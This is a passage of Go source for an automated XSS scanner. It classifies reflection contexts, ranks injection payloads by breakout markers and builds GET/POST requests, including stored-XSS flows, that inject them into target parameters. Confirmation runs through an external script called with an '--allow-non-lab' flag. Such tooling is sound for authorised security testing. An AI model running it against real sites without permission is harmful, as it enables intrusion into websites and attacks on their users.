			DOMStatus:   charStatusInText(domText, marker, idx, ch),
			FinalStatus: charStatusInText(finalText, marker, idx, ch),
		})
	}
	return out
}

func splitCharBuckets(statuses []CharStatus) ([]string, []string, []string) {
	allowed := []string{}
	blocked := []string{}
	converted := []string{}

	for _, entry := range statuses {
		stateSet := map[string]bool{
			entry.RawStatus:   true,
			entry.DOMStatus:   true,
			entry.FinalStatus: true,
		}

		switch {
		case stateSet["allowed"]:
			allowed = append(allowed, entry.Char)
		case stateSet["escaped_html"] || stateSet["decoded_once"] || stateSet["escaped_url"] || stateSet["escaped_js"]:
			converted = append(converted, entry.Char)
		default:
			blocked = append(blocked, entry.Char)
		}
	}

	return dedupeStrings(allowed), dedupeStrings(blocked), dedupeStrings(converted)
}

func detectSinkCandidates(body, marker string) []SinkCandidate {
	if body == "" || marker == "" {
		return nil
	}

	idx := strings.Index(body, marker)
	if idx == -1 {
		return nil
	}

	left := body[:idx]
	snippet := snippetAround(body, marker, 180)
	out := make([]SinkCandidate, 0, 4)

	tag := ""
	if m := tagMatchRe.FindStringSubmatch(left); len(m) > 1 {
		tag = strings.ToLower(strings.TrimSpace(m[1]))
	}

	attr := ""
	if m := attrMatchRe.FindStringSubmatch(left); len(m) > 1 {
		attr = strings.ToLower(strings.TrimSpace(m[1]))
	}

	quoteType := ""
	attrType := ""

	switch {
	case htmlAttrDqRe.MatchString(left):
		quoteType = `"`
	case htmlAttrSqRe.MatchString(left):
		quoteType = `'`
	case htmlAttrUqRe.MatchString(left):
		quoteType = "unquoted"
	}

	if attr != "" {
		switch {
		case eventAttributes[attr]:
			attrType = "event"
		case urlAttributes[attr]:
			attrType = "url"
		case styleAttributes[attr]:
			attrType = "style"
		case srcdocAttributes[attr]:
			attrType = "srcdoc"
		case plainAttributes[attr]:
			attrType = "plain"
		default:
			attrType = "unknown"
		}

		out = append(out, SinkCandidate{
			Tag:           tag,
			Attribute:     attr,
			AttributeType: attrType,
			QuoteType:     quoteType,
			Source:        "raw_response",
			Snippet:       snippet,
		})
		return out
	}

	if scriptBlockRe.MatchString(left) {
		out = append(out, SinkCandidate{
			Tag:           "script",
			AttributeType: "javascript",
			Source:        "raw_response",
			Snippet:       snippet,
		})
		return out
	}

	out = append(out, SinkCandidate{
		Tag:           tag,
		AttributeType: "html_text",
		Source:        "raw_response",
		Snippet:       snippet,
	})

	return out
}

// pageResultsToEntries converts Phase 2 results into Entry objects for Phase 3.
func pageResultsToEntries(results []PageResult) []Entry {
	entries := make([]Entry, 0, len(results))
	for _, r := range results {
		e := Entry{
			URL:             r.URL,
			BaseTestURL:     r.BaseTestURL,
			RequestMethod:   r.RequestMethod,
			Reflected:       r.Reflected,
			ReflectedParams: r.ReflectedParams,
		}
		for _, pr := range r.Results {
			tag := pr.Tag
			attr := pr.Attribute
			qt := pr.QuoteType
			pc := ParamCheck{
				Param:          pr.Param,
				Reflected:      pr.Reflected,
				Contexts:       pr.Contexts,
				PrimaryContext: pr.PrimaryContext,
				Tag:            &tag,
				Attribute:      &attr,
				QuoteType:      &qt,
				Allowed:        pr.Allowed,
				Blocked:        pr.Blocked,
				Converted:      pr.Converted,
			}
			e.Results = append(e.Results, pc)
		}
		entries = append(entries, e)
	}
	return entries
}

func cloneParamChecks(results []ParamResult, onlyParams map[string]bool) []ParamCheck {
	out := make([]ParamCheck, 0, len(results))
	for _, pr := range results {
		if len(onlyParams) > 0 && !onlyParams[pr.Param] {
			continue
		}
		tag := pr.Tag
		attr := pr.Attribute
		qt := pr.QuoteType
		out = append(out, ParamCheck{
			Param:          pr.Param,
			Reflected:      pr.Reflected,
			Contexts:       append([]string{}, pr.Contexts...),
			PrimaryContext: pr.PrimaryContext,
			Tag:            &tag,
			Attribute:      &attr,
			QuoteType:      &qt,
			Allowed:        append([]string{}, pr.Allowed...),
			Blocked:        append([]string{}, pr.Blocked...),
			Converted:      append([]string{}, pr.Converted...),
		})
	}
	return out
}

func storedFindingsToEntries(results []PageResult, findings []StoredFinding) []Entry {
	if len(findings) == 0 {
		return nil
	}
	resultByRoute := map[string]PageResult{}
	for _, r := range results {
		for _, key := range []string{normalizeRouteLoose(r.URL), normalizeRouteLoose(r.BaseTestURL)} {
			if key == "" {
				continue
			}
			if _, ok := resultByRoute[key]; !ok {
				resultByRoute[key] = r
			}
		}
	}
	type group struct {
		submit string
		sink   string
		method string
		params map[string]bool
	}
	groups := map[string]*group{}
	for _, f := range findings {
		k := normalizeRouteLoose(f.SubmitURL) + "|" + normalizeRouteLoose(f.SinkURL) + "|" + strings.ToUpper(strings.TrimSpace(f.Method))
		g := groups[k]
		if g == nil {
			g = &group{submit: f.SubmitURL, sink: f.SinkURL, method: strings.ToUpper(strings.TrimSpace(f.Method)), params: map[string]bool{}}
			groups[k] = g
		}
		g.params[f.Param] = true
	}
	entries := make([]Entry, 0, len(groups))
	for _, g := range groups {
		sinkResult, ok := resultByRoute[normalizeRouteLoose(g.sink)]
		if !ok {
			continue
		}
		reflectedParams := make([]string, 0, len(g.params))
		for p := range g.params {
			reflectedParams = append(reflectedParams, p)
		}
		sort.Strings(reflectedParams)
		res := cloneParamChecks(sinkResult.Results, g.params)
		if len(res) == 0 {
			continue
		}
		entries = append(entries, Entry{
			URL:             g.sink,
			BaseTestURL:     g.submit,
			SinkURL:         g.sink,
			RequestMethod:   g.method,
			Stored:          true,
			Reflected:       true,
			ReflectedParams: reflectedParams,
			Results:         res,
		})
	}
	sort.Slice(entries, func(i, j int) bool {
		if entries[i].BaseTestURL != entries[j].BaseTestURL {
			return entries[i].BaseTestURL < entries[j].BaseTestURL
		}
		return entries[i].URL < entries[j].URL
	})
	return entries
}

func dedupePhase3Entries(entries []Entry) []Entry {
	seen := map[string]bool{}
	out := make([]Entry, 0, len(entries))
	for _, e := range entries {
		key := strings.ToUpper(strings.TrimSpace(e.RequestMethod)) + "|" + normalizeRouteLoose(e.BaseTestURL) + "|" + normalizeRouteLoose(firstNonEmpty(e.SinkURL, e.URL)) + "|" + fmt.Sprintf("%v", e.Stored)
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, e)
	}
	return out
}

func filterEntriesForStoredFlow(entries []Entry, findings []StoredFinding) []Entry {
	if len(entries) == 0 || len(findings) == 0 {
		return entries
	}

	storedByRoute := map[string]map[string]bool{}
	addStoredParam := func(route, param string) {
		route = normalizeRouteLoose(route)
		param = strings.TrimSpace(param)
		if route == "" || param == "" {
			return
		}
		if _, ok := storedByRoute[route]; !ok {
			storedByRoute[route] = map[string]bool{}
		}
		storedByRoute[route][param] = true
	}
	for _, f := range findings {
		addStoredParam(f.SourceURL, f.Param)
		addStoredParam(f.SubmitURL, f.Param)
		addStoredParam(f.SinkURL, f.Param)
	}

	overlaps := func(have []string, wanted map[string]bool) bool {
		if len(have) == 0 || len(wanted) == 0 {
			return false
		}
		for _, p := range have {
			if wanted[p] {
				return true
			}
		}
		return false
	}

	out := make([]Entry, 0, len(entries))
	for _, e := range entries {
		if e.Stored {
			out = append(out, e)
			continue
		}

		checkRoutes := []string{
			normalizeRouteLoose(firstNonEmpty(e.BaseTestURL, e.URL)),
			normalizeRouteLoose(firstNonEmpty(e.SinkURL, e.URL)),
			normalizeRouteLoose(e.URL),
		}
		skip := false
		for _, route := range checkRoutes {
			if params, ok := storedByRoute[route]; ok && overlaps(e.ReflectedParams, params) {
				skip = true
				break
			}
		}
		if skip {
			continue
		}

		out = append(out, e)
	}
	return out
}

// ─────────────────────────────────────────────
//  Phase 3 – XSS payload scanning
// ─────────────────────────────────────────────

func loadPayloads(path string) ([]string, error) {
	info, err := os.Stat(path)
	if err != nil || info.IsDir() {
		return nil, fmt.Errorf("payload file not found: %s", path)
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	seen := make(map[string]struct{})
	var payloads []string
	for _, line := range strings.Split(string(data), "\n") {
		s := strings.TrimSpace(line)
		if s == "" || strings.HasPrefix(s, "#") {
			continue
		}
		if _, ok := seen[s]; ok {
			continue
		}
		seen[s] = struct{}{}
		payloads = append(payloads, s)
	}
	if len(payloads) == 0 {
		return nil, errors.New("no payloads found in payload file")
	}
	return payloads, nil
}

// ─────────────────────────────────────────────
// Payload family classifier + coverage-aware selector
// Drop this into test.go
// Then use:
//   family := classifyPayloadFamilyFromCheck(pr)
//   filtered := filterPayloadsForFamily(allPayloads, family)
// or for reflectedParam:
//   family := classifyPayloadFamilyRP(rp)
// ─────────────────────────────────────────────

type PayloadFamily string

const (
	FamilyHTMLText        PayloadFamily = "html_text_probe"
	FamilyHTMLComment     PayloadFamily = "html_comment_probe"
	FamilyAttrDQ          PayloadFamily = "attr_dq_probe"
	FamilyAttrSQ          PayloadFamily = "attr_sq_probe"
	FamilyAttrUQ          PayloadFamily = "attr_uq_probe"
	FamilyURLAttr         PayloadFamily = "url_attr_probe"
	FamilyEventAttr       PayloadFamily = "event_attr_probe"
	FamilyScriptBlock     PayloadFamily = "script_block_probe"
	FamilyScriptStringDQ  PayloadFamily = "script_string_dq_probe"
	FamilyScriptStringSQ  PayloadFamily = "script_string_sq_probe"
	FamilyStyleAttr       PayloadFamily = "style_attr_probe"
	FamilySrcdoc          PayloadFamily = "srcdoc_probe"
	FamilyJSONString      PayloadFamily = "json_string_probe"
	FamilyTemplate        PayloadFamily = "template_probe"
	FamilyGenericFallback PayloadFamily = "generic_fallback_probe"
)

func strPtrVal(s *string) string {
	if s == nil {
		return ""
	}
	return *s
}

func normalizeContextForFamily(ctx string) string {
	switch strings.ToLower(strings.TrimSpace(ctx)) {
	case "html_body":
		return "html_text"
	case "html_attr_double_quote":
		return "html_attribute_double"
	case "html_attr_single_quote":
		return "html_attribute_single"
	case "html_attr_unquoted":
		return "html_attribute_unquoted"
	case "js_string_double_quote":
		return "javascript_string_double"
	case "js_string_single_quote":
		return "javascript_string_single"
	case "script_block":
		return "javascript"
	case "url_context":
		return "url_attribute"
	default:
		return strings.ToLower(strings.TrimSpace(ctx))
	}
}

func familyForValues(primaryContext, attr, attrType, quoteType, tag string) PayloadFamily {
	ctx := normalizeContextForFamily(primaryContext)
	attr = strings.ToLower(strings.TrimSpace(attr))
	attrType = strings.ToLower(strings.TrimSpace(attrType))
	quoteType = strings.ToLower(strings.TrimSpace(quoteType))
	tag = strings.ToLower(strings.TrimSpace(tag))

	switch {
	case attrType == "event" || strings.HasPrefix(attr, "on"):
		return FamilyEventAttr

	case attrType == "url" || ctx == "url_attribute" ||
		attr == "href" || attr == "src" || attr == "action" || attr == "formaction" ||
		attr == "poster" || attr == "data" || attr == "xlink:href":
		return FamilyURLAttr

	case attrType == "style" || attr == "style":
		return FamilyStyleAttr

	case attrType == "srcdoc" || attr == "srcdoc":
		return FamilySrcdoc

	case ctx == "javascript":
		return FamilyScriptBlock

	case ctx == "javascript_string_double":
		return FamilyScriptStringDQ

	case ctx == "javascript_string_single":
		return FamilyScriptStringSQ

	case ctx == "html_comment":
		return FamilyHTMLComment

	case ctx == "html_attribute_double":
		return FamilyAttrDQ

	case ctx == "html_attribute_single":
		return FamilyAttrSQ

	case ctx == "html_attribute_unquoted":
		return FamilyAttrUQ

	case strings.Contains(tag, "template"):
		return FamilyTemplate

	case strings.Contains(ctx, "json"):
		return FamilyJSONString

	default:
		return FamilyHTMLText
	}
}

func classifyPayloadFamilyFromCheck(pr ParamCheck) PayloadFamily {
	return familyForValues(
		pr.PrimaryContext,
		strPtrVal(pr.Attribute),
		"", // ParamCheck doesn't carry AttributeType
		strPtrVal(pr.QuoteType),
		strPtrVal(pr.Tag),
	)
}

func classifyPayloadFamilyFromResult(pr ParamResult) PayloadFamily {
	return familyForValues(
		pr.PrimaryContext,
		pr.Attribute,
		pr.AttributeType,
		pr.QuoteType,
		pr.Tag,
	)
}

func classifyPayloadFamilyRP(rp reflectedParam) PayloadFamily {
	return familyForValues(
		rp.Context,
		rp.Attribute,
		"", // reflectedParam doesn't carry AttributeType
		rp.QuoteType,
		rp.Tag,
	)
}

func familyPriorityOrder(primary PayloadFamily) []PayloadFamily {
	seen := map[PayloadFamily]bool{}
	out := make([]PayloadFamily, 0, 4)

	add := func(f PayloadFamily) {
		if f == "" || seen[f] {
			return
		}
		seen[f] = true
		out = append(out, f)
	}

	add(primary)

	switch primary {
	case FamilyEventAttr:
		add(FamilyScriptStringDQ)
		add(FamilyScriptStringSQ)
		add(FamilyAttrDQ)

	case FamilyURLAttr:
		add(FamilyAttrDQ)
		add(FamilyAttrSQ)
		add(FamilyAttrUQ)

	case FamilyAttrDQ:
		add(FamilyHTMLText)
		add(FamilyEventAttr)

	case FamilyAttrSQ:
		add(FamilyHTMLText)
		add(FamilyEventAttr)

	case FamilyAttrUQ:
		add(FamilyHTMLText)
		add(FamilyEventAttr)

	case FamilyScriptStringDQ:
		add(FamilyScriptBlock)
		add(FamilyEventAttr)

	case FamilyScriptStringSQ:
		add(FamilyScriptBlock)
		add(FamilyEventAttr)

	case FamilyScriptBlock:
		add(FamilyHTMLText)
		add(FamilyEventAttr)

	case FamilyHTMLComment:
		add(FamilyHTMLText)
		add(FamilyAttrDQ)

	case FamilyStyleAttr:
		add(FamilyURLAttr)
		add(FamilyAttrDQ)

	case FamilySrcdoc:
		add(FamilyHTMLText)
		add(FamilyScriptBlock)

	case FamilyTemplate:
		add(FamilyHTMLText)
		add(FamilyHTMLComment)

	default:
		add(FamilyAttrDQ)
		add(FamilyURLAttr)
	}

	add(FamilyGenericFallback)
	return out
}

func scorePayloadForFamily(payload string, family PayloadFamily) int {
	p := strings.ToLower(payload)
	score := 0

	switch family {
	case FamilyHTMLText:
		if strings.Contains(p, "<svg") {
			score += 35
		}
		if strings.Contains(p, "<img") {
			score += 28
		}
		if strings.Contains(p, "<script") {
			score += 24
		}
		if strings.Contains(p, "onload=") || strings.Contains(p, "onerror=") {
			score += 20
		}

	case FamilyHTMLComment:
		if strings.Contains(p, "-->") {
			score += 45
		}
		if strings.Contains(p, "<svg") || strings.Contains(p, "<img") {
			score += 15
		}

	case FamilyAttrDQ:
		if strings.Contains(payload, `"`) {
			score += 40
		}
		if strings.Contains(p, " autofocus") {
			score += 12
		}
		if strings.Contains(p, " onfocus=") || strings.Contains(p, " onerror=") {
			score += 25
		}

	case FamilyAttrSQ:
		if strings.Contains(payload, `'`) {
			score += 40
		}
		if strings.Contains(p, " autofocus") {
			score += 12
		}
		if strings.Contains(p, " onfocus=") || strings.Contains(p, " onerror=") {
			score += 25
		}

	case FamilyAttrUQ:
		if strings.Contains(payload, " ") || strings.Contains(payload, "\t") {
			score += 32
		}
		if strings.Contains(p, ">") {
			score += 15
		}
		if strings.Contains(p, "onfocus=") || strings.Contains(p, "onerror=") {
			score += 22
		}

	case FamilyURLAttr:
		if strings.Contains(p, "javascript:") {
			score += 45
		}
		if strings.Contains(p, "data:text/html") {
			score += 32
		}
		if strings.Contains(p, "%0a") || strings.Contains(p, "%0d") {
			score += 18
		}

	case FamilyEventAttr:
		if strings.Contains(p, "confirm(") || strings.Contains(p, "alert(") || strings.Contains(p, "prompt(") {
			score += 40
		}
		if strings.Contains(p, "eval(") {
			score += 18
		}

	case FamilyScriptBlock:
		if strings.Contains(p, "</script") {
			score += 42
		}
		if strings.Contains(p, "confirm(") || strings.Contains(p, "alert(") {
			score += 25
		}

	case FamilyScriptStringDQ:
		if strings.Contains(payload, `"`) {
			score += 40
		}
		if strings.Contains(p, "</script") {
			score += 28
		}

	case FamilyScriptStringSQ:
		if strings.Contains(payload, `'`) {
			score += 40
		}
		if strings.Contains(p, "</script") {
			score += 28
		}

	case FamilyStyleAttr:
		if strings.Contains(p, "expression(") {
			score += 32
		}
		if strings.Contains(p, "javascript:") {
			score += 25
		}
		if strings.Contains(p, "-o-link") || strings.Contains(p, "behavior:") {
			score += 20
		}

	case FamilySrcdoc:
		if strings.Contains(p, "<svg") || strings.Contains(p, "<img") || strings.Contains(p, "<script") {
			score += 35
		}

	case FamilyJSONString:
		if strings.Contains(payload, `"`) {
			score += 22
		}
		if strings.Contains(p, `\u003c`) {
			score += 18
		}
		if strings.Contains(p, "</script") || strings.Contains(p, "<svg") {
			score += 15
		}

	case FamilyTemplate:
		if strings.Contains(p, "{{") || strings.Contains(p, "${") {
			score += 24
		}
		if strings.Contains(p, "<svg") {
			score += 18
		}
	}

	score -= min(len(payload)/24, 12)
	return score
}

func filterPayloadsForFamily(allPayloads []string, family PayloadFamily) []string {
	type scored struct {
		P string
		S int
	}

	candidates := make([]scored, 0, len(allPayloads))
	seen := map[string]bool{}

	for _, raw := range allPayloads {
		p := normalizePayload(raw)
		if p == "" || seen[p] {
			continue
		}
		seen[p] = true

		if !payloadMatchesFamily(p, family) {
			continue
		}

		score := scorePayloadForFamily(p, family) + scorePayloadBase(p)
		candidates = append(candidates, scored{P: p, S: score})
	}

	sort.SliceStable(candidates, func(i, j int) bool {
		if candidates[i].S == candidates[j].S {
			return len(candidates[i].P) < len(candidates[j].P)
		}
		return candidates[i].S > candidates[j].S
	})

	limit := 12
	switch family {
	case FamilyGenericFallback:
		limit = 6
	case FamilyHTMLText, FamilyURLAttr, FamilyEventAttr, FamilyScriptBlock:
		limit = 16
	}

	if len(candidates) > limit {
		candidates = candidates[:limit]
	}

	out := make([]string, 0, len(candidates))
	for _, c := range candidates {
		out = append(out, c.P)
	}
	return out
}

func choosePayloadsByFamily(allPayloads []string, primary PayloadFamily) []string {
	order := familyPriorityOrder(primary)
	seen := map[string]bool{}
	out := make([]string, 0, 24)

	for _, fam := range order {
		for _, p := range filterPayloadsForFamily(allPayloads, fam) {
			if seen[p] {
				continue
			}
			seen[p] = true
			out = append(out, p)
		}
	}

	return out
}

// Optional: group reflected params by family before scanning.
func groupParamsByFamily(params []reflectedParam) map[PayloadFamily][]reflectedParam {
	out := map[PayloadFamily][]reflectedParam{}
	for _, rp := range params {
		fam := classifyPayloadFamilyRP(rp)
		out[fam] = append(out[fam], rp)
	}
	return out
}

// Optional: family-aware selector for reflectedParam groups.
func choosePayloadsForParams(allPayloads []string, params []reflectedParam) []string {
	if len(params) == 0 {
		return nil
	}

	primaryFamily := classifyPayloadFamilyRP(params[0])
	best := choosePayloadsByFamily(allPayloads, primaryFamily)

	// Small secondary expansion from remaining params for extra coverage.
	if len(params) > 1 {
		seen := map[string]bool{}
		for _, p := range best {
			seen[p] = true
		}
		for i := 1; i < len(params) && i < 3; i++ {
			for _, p := range choosePayloadsByFamily(allPayloads, classifyPayloadFamilyRP(params[i])) {
				if seen[p] {
					continue
				}
				seen[p] = true
				best = append(best, p)
				if len(best) >= 24 {
					return best
				}
			}
		}
	}

	return best
}

func verifyWithPython(req requestSpec, timeoutMs int) bool {
	if _, err := os.Stat("ptconfirm.py"); err != nil {
		return false
	}

	method := req.Method
	if method == "" {
		method = http.MethodGet
	}

	b64URL := base64.StdEncoding.EncodeToString([]byte(req.URL))
	args := []string{
		"ptconfirm.py",
		"-b", b64URL,
		"--method", method,
		"--timeout", fmt.Sprintf("%d", timeoutMs),
		"--allow-non-lab",
	}

	if len(globalCookies) > 0 {
		cookieParts := make([]string, 0, len(globalCookies))
		for _, c := range globalCookies {
			cookieParts = append(cookieParts, fmt.Sprintf("%s=%s", c.Name, c.Value))
		}
		args = append(args, "--cookies", strings.Join(cookieParts, "; "))
	}

	if method == http.MethodPost && req.Body != "" {
		b64Body := base64.StdEncoding.EncodeToString([]byte(req.Body))
		args = append(args, "--body-b64", b64Body)
	}

	cmd := exec.Command("python3", args...)
	return cmd.Run() == nil
}

func decodeBackslashXSequences(s string) string {
	re := regexp.MustCompile(`\\x([0-9a-fA-F]{2})`)
	return re.ReplaceAllStringFunc(s, func(m string) string {
		sub := re.FindStringSubmatch(m)
		if len(sub) != 2 {
			return m
		}
		var b byte
		_, err := fmt.Sscanf(sub[1], "%02x", &b)
		if err != nil {
			return m
		}
		return string([]byte{b})
	})
}

func decodeBackslashUSequences(s string) string {
	re := regexp.MustCompile(`\\u([0-9a-fA-F]{4})`)
	return re.ReplaceAllStringFunc(s, func(m string) string {
		sub := re.FindStringSubmatch(m)
		if len(sub) != 2 {
			return m
		}
		var r rune
		_, err := fmt.Sscanf(sub[1], "%04x", &r)
		if err != nil {
			return m
		}
		return string(r)
	})
}

func normalizePayload(payload string) string {
	p := strings.TrimSpace(payload)
	p = decodeBackslashUSequences(p)
	p = decodeBackslashXSequences(p)
	return p
}

func charSetFromStrings(items []string) map[rune]struct{} {
	out := make(map[rune]struct{}, len(items))
	for _, s := range items {
		for _, r := range s {
			out[r] = struct{}{}
		}
	}
	return out
}

func specialCharsUsedXSS(payload string) map[rune]struct{} {
	out := make(map[rune]struct{})
	for _, ch := range payload {
		if !unicode.IsLetter(ch) && !unicode.IsDigit(ch) && !unicode.IsSpace(ch) {
			out[ch] = struct{}{}
		}
	}
	return out
}

func payloadViability(payload string, rp reflectedParam) (bool, int, string) {
	chars := specialCharsUsedXSS(payload)
	score := 0
	reasons := []string{}
	for ch := range chars {
		if _, ok := rp.Blocked[ch]; ok {
			return false, -9999, fmt.Sprintf("blocked char %q for %s", string(ch), rp.Param)
		}
		if _, ok := rp.Allowed[ch]; ok {
			score += 4
		} else if _, ok := rp.Converted[ch]; ok {
			score++
			reasons = append(reasons, fmt.Sprintf("%q converted", string(ch)))
		}
	}
	switch rp.Context {
	case "html_comment":
		if strings.Contains(payload, "-->") {
			score += 35
			reasons = append(reasons, "comment breakout")
		}
	case "html_attr_double_quote":
		if strings.Contains(payload, `"`) {
			score += 26
			reasons = append(reasons, "double-quote breakout")
		}
	case "html_attr_single_quote":
		if strings.Contains(payload, `'`) {
			score += 26
			reasons = append(reasons, "single-quote breakout")
		}
	case "html_attr_unquoted":
		if strings.Contains(payload, " ") || strings.Contains(payload, "\t") || strings.Contains(payload, ">") {
			score += 24
			reasons = append(reasons, "unquoted attr breakout")
		}
	case "js_string_double_quote":
		if strings.Contains(payload, `"`) {
			score += 28
			reasons = append(reasons, "JS double-string breakout")
		}
	case "js_string_single_quote":
		if strings.Contains(payload, `'`) {
			score += 28
			reasons = append(reasons, "JS single-string breakout")
		}
	case "script_block":
		low := strings.ToLower(payload)
		if strings.Contains(low, "</script") || strings.Contains(low, "alert(") || strings.Contains(low, "confirm(") || strings.Contains(low, "prompt(") {
			score += 24
			reasons = append(reasons, "script-block execution")
		}
	case "html_body":
		if strings.Contains(payload, "<") {
			score += 18
			reasons = append(reasons, "HTML injection")
		}
	case "url_context":
		if strings.Contains(strings.ToLower(payload), "javascript:") {
			score += 24
			reasons = append(reasons, "URL javascript scheme")
		}
	}
	if rp.Attribute != "" {
		attr := strings.ToLower(rp.Attribute)
		if strings.HasPrefix(attr, "on") {
			low := strings.ToLower(payload)
			if strings.Contains(low, "alert(") || strings.Contains(low, "confirm(") || strings.Contains(low, "prompt(") {
				score += 24
				reasons = append(reasons, "event handler sink")
			}
		}
		if attr == "href" || attr == "src" || attr == "action" {
			low := strings.ToLower(payload)
			if strings.Contains(low, "javascript:") || strings.Contains(low, "data:") {
				score += 18
				reasons = append(reasons, "URL-valued sink")
			}
		}
	}
	if rp.Tag != "" {
		switch strings.ToLower(rp.Tag) {
		case "script", "svg", "img", "iframe":
			score += 6
			reasons = append(reasons, "high-value tag context")
		}
	}
	score += rp.Score / 6
	if len(reasons) == 0 {
		reasons = append(reasons, "general viable payload")
	}
	return true, score, strings.Join(reasons, "; ")
}

func payloadViableForAnyReflectedParam(payload string, params []reflectedParam) (bool, int, string) {
	bestScore := -9999
	bestReason := ""
	okAny := false
	for _, p := range params {
		ok, score, reason := payloadViability(payload, p)
		if ok {
			okAny = true
			if score > bestScore {
				bestScore = score
				bestReason = fmt.Sprintf("%s [%s]", reason, p.Param)
			}
		}
	}
	return okAny, bestScore, bestReason
}

func encodeForQueryValue(payload string) string {
	escaped := neturl.QueryEscape(payload)
	replacer := strings.NewReplacer(
		"%25", "%", "%3C", "<", "%3c", "<", "%3E", ">", "%3e", ">",
		"%22", `"`, "%27", "'", "%60", "`", "%28", "(", "%29", ")",
		"%2F", "/", "%2f", "/", "%3A", ":", "%3a", ":", "%3B", ";", "%3b", ";",
		"%2C", ",", "%2c", ",", "%2B", "+", "%2b", "+", "%2D", "-", "%2d", "-",
		"%2E", ".", "%2e", ".", "%5F", "_", "%5f", "_", "%7E", "~", "%7e", "~",
		"%21", "!", "%2A", "*", "%2a", "*", "%5B", "[", "%5b", "[",
		"%5D", "]", "%5d", "]", "%7B", "{", "%7b", "{", "%7D", "}", "%7d", "}",
		"%5C", "\\", "%5c", "\\", "%7C", "|", "%7c", "|", "%3D", "=", "%3d", "=",
		"+", "%20",
	)
	return replacer.Replace(escaped)
}

func replaceParamValue(rawURL, param, newValue string) string {
	re := regexp.MustCompile(`([?&])` + regexp.QuoteMeta(param) + `=[^&]*`)
	replaced := re.ReplaceAllString(rawURL, "${1}"+param+"="+newValue)
	if replaced != rawURL {
		return replaced
	}
	sep := "?"
	if strings.Contains(rawURL, "?") {
		sep = "&"
	}
	return rawURL + sep + param + "=" + newValue
}

func extractCurrentParamValue(rawURL, param string) string {
	re := regexp.MustCompile(`(?:[?&])` + regexp.QuoteMeta(param) + `=([^&]*)`)
	m := re.FindStringSubmatch(rawURL)
	if len(m) == 2 {
		return m[1]
	}
	return ""
}

func inferRequestMethod(entry Entry, params []reflectedParam) string {
	if m := strings.ToUpper(strings.TrimSpace(entry.RequestMethod)); m == http.MethodGet || m == http.MethodPost {
		return m
	}
	if entry.Stored {
		return http.MethodPost
	}

	base := entry.BaseTestURL
	if base == "" {
		base = entry.URL
	}
	if u, err := neturl.Parse(base); err == nil {
		q := u.Query()
		for _, p := range params {
			if _, ok := q[p.Param]; ok {
				return http.MethodGet
			}
		}
		if len(q) > 0 {
			return http.MethodGet
		}
	}
	return http.MethodGet
}

func joinPostBody(params []reflectedParam, payload string) string {
	vals := neturl.Values{}
	for _, p := range params {
		vals.Set(p.Param, payload)
	}
	return vals.Encode()
}

func buildBatchRequest(entry Entry, params []reflectedParam, payload string) requestSpec {
	base := entry.BaseTestURL
	if base == "" {
		base = entry.URL
	}
	viewURL := entry.SinkURL
	if viewURL == "" {
		viewURL = entry.URL
	}
	method := inferRequestMethod(entry, params)
	if method == http.MethodGet {
		encodedPayload := encodeForQueryValue(payload)
		u := base
		for _, p := range params {
			original := extractCurrentParamValue(u, p.Param)
			newValue := original + encodedPayload + strings.ToLower(original)
			u = replaceParamValue(u, p.Param, newValue)
		}
		return requestSpec{Method: http.MethodGet, URL: u, ViewURL: viewURL, Stored: entry.Stored}
	}
	return requestSpec{
		Method:      http.MethodPost,
		URL:         base,
		ViewURL:     viewURL,
		Body:        joinPostBody(params, payload),
		ContentType: "application/x-www-form-urlencoded",
		Stored:      entry.Stored,
	}
}

func buildSingleParamRequest(entry Entry, param, payload string) requestSpec {
	base := entry.BaseTestURL
	if base == "" {
		base = entry.URL
	}
	viewURL := entry.SinkURL
	if viewURL == "" {
		viewURL = entry.URL
	}
	method := inferRequestMethod(entry, []reflectedParam{{Param: param}})
	if method == http.MethodGet {
		original := extractCurrentParamValue(base, param)
		encodedPayload := encodeForQueryValue(payload)
		newValue := original + encodedPayload + strings.ToLower(original)
		return requestSpec{Method: http.MethodGet, URL: replaceParamValue(base, param, newValue), ViewURL: viewURL, Stored: entry.Stored}
	}
	return requestSpec{
		Method:      http.MethodPost,
		URL:         base,
		ViewURL:     viewURL,
		Body:        neturl.Values{param: []string{payload}}.Encode(),
		ContentType: "application/x-www-form-urlencoded",
		Stored:      entry.Stored,
	}
}

func proofTargetForLog(req requestSpec) string {
	base := req.URL
	if req.Method == http.MethodPost {
		if req.Body == "" {
			base = req.URL + " [POST]"
		} else {
			base = req.URL + " [POST " + req.Body + "]"
		}
	}
	if req.Stored && req.ViewURL != "" && normalizeRouteLoose(req.ViewURL) != normalizeRouteLoose(req.URL) {
		return base + " => VIEW " + req.ViewURL
	}
	return base
}

func scorePayloadBase(payload string) int {
	low := strings.ToLower(payload)
	score := 0
	if strings.Contains(payload, "-->") {
		score += 30
	}
	if strings.Contains(low, "<svg") {
		score += 25
	}
	if strings.Contains(low, "<img") {
		score += 22
	}
	if strings.Contains(low, "onload") {
		score += 18
	}
	if strings.Contains(low, "onerror") {
		score += 18
	}
	if strings.Contains(low, "prompt") {
		score += 15
	} else if strings.Contains(low, "confirm") {
		score += 12
	} else if strings.Contains(low, "alert") {
		score += 10
	}
	if strings.Contains(low, "javascript:") {
		score += 8
	}
	if strings.Contains(low, "<iframe") {
		score += 6
	}
	score -= min(len(payload)/12, 20)
	return score
}

func reflectionVariants(payload string) []string {
	vars := []string{
		payload,
		htmlEscapeLite(payload),
		neturl.QueryEscape(payload),
		strings.ToLower(neturl.QueryEscape(payload)),
		unicodeEscapeASCII(payload),
	}
	seen := map[string]struct{}{}
	out := make([]string, 0, len(vars))
	for _, v := range vars {
		if v == "" {
			continue
		}
		if _, ok := seen[v]; ok {
			continue
		}
		seen[v] = struct{}{}
		out = append(out, v)
	}
	return out
}

func htmlEscapeLite(s string) string {
	r := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;", "'", "&#39;")
	return r.Replace(s)
}

func unicodeEscapeASCII(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r < 128 && !unicode.IsLetter(r) && !unicode.IsDigit(r) {
			b.WriteString(fmt.Sprintf("\\u%04x", r))
		} else {
			b.WriteRune(r)
		}
	}
	return b.String()
}

// newXSSHTTPClient creates an HTTP client that injects cookies on every request.
func newXSSHTTPClient(timeoutMs int) *http.Client {
	base := &http.Transport{
		MaxIdleConns:        2048,
		MaxIdleConnsPerHost: 256,
		DisableCompression:  false,
		ForceAttemptHTTP2:   true,
	}
	return &http.Client{
